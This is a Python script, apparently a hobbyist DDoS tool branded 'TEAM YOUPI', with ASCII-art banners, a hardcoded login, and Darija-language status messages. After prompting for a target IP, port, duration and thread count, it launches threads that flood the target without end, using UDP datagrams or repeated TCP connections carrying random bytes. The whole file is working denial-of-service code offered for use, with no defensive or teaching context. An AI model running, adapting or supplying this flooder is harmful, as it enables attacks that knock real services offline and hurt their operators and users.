import random
import socket
import threading
import platform
import codecs
import struct
import time
import socket
import sys
import os

###### TEAM YOUPI!!! #####
os.system("clear")
os.system("None")
print("\033[32m DDoS 丶YOUPI丶Is Loding ")
time.sleep(2)
print("Loading...")
os.system("clear")

#### Login       

attemps = 0

while attemps < 100:
    username = input('\033[34m Your Username : ')
    password = input('\033[34m Your Password : ')
    if username == 'YOUPI' and password == 'YOUPI':
        print('Mrhba Bik M3ana Fi Team!!')
        break
    else:
        print('\033[31m username w password Mshi Homa')
        attemps += 1
        continue
os.system("clear")

print("DDoS Is Loding : "+platform.system())

if platform.system() == 'Windows':

    print("""
 TEAM YOUPI is Loding... :



╭╮╭╮╭━━┳╮╱╱╱╱╱╱╭╮
┃┃┣┫┣━━┣╋━╮╭━┳┳╯┣┳┳━╮
┃╰┫┃┃━━┫┃╋╰┫┃┃┃╋┃┃┃╋╰╮
╰━┻╯╰━━┻┻━━┻┻━┻━╋╮┣━━╯
╱╱╱╱╱╱╱╱╱╱╱╱╱╱╱╱╰━╯  """)
else :
    print("""
    '\033[31m'
 TEAM | Li ZiandyaIs Loding... :

    
▒█░░░ ░▀░ 
▒█░░░ ▀█▀ 
▒█▄▄█ ▀▀▀ 

▒█▀▀▀█ ░▀░ █▀▀█ █▀▀▄ █▀▀▄ █░░█ █▀▀█ 
░▄▄▄▀▀ ▀█▀ █▄▄█ █░░█ █░░█ █▄▄█ █▄▄█ 
▒█▄▄▄█ ▀▀▀ ▀░░▀ ▀░░▀ ▀▀▀░ ▄▄▄█ ▀░░▀
 
  
    youpi
youpi
    Devloper : YOUPI
    Owner : YOUPI
            """)


print('DDos On')
ip= str(input("                    Ip :"))
port= int(input("                    port :"))
choice = str(input("                   Your Attack? (y/n) only :"))
times= int(input("                   Time :"))
threads= int(input("                    threads:"))
fake_ip = '154.121.76.200'
#Starting Attacking
def run():
    data = random._urandom(1024)
    i = random.choice(("[-]","[•]","[×]"))
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            addr = (str(ip),int(port))
            for x in range(times):
                s.sendto(data,addr)
            print(i +"TEAM '\033[31m | Li Ziandya' TA9TA7EM!!!!")
        except:
            print("[!] YOUPI Y9TA7EM!!!!")

def run2():
    data = random._urandom(16)
    i = random.choice(("[-]","[+]","[x]"))
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((ip,port))
            s.send(data)
            for x in range(times):
                s.send(data)
            print(i +"TEAM '\033[32m | Li Ziandya' YA9TA7EM!!!!")
        except:
            s.close()
            print("[*] YOUPI YA9TA7EM!!!!")
            
for y in range(threads):
    if choice == 'y':
        th = threading.Thread(target = run)
        th.start()
    else:
        th = threading.Thread(target = run2)
        th.start()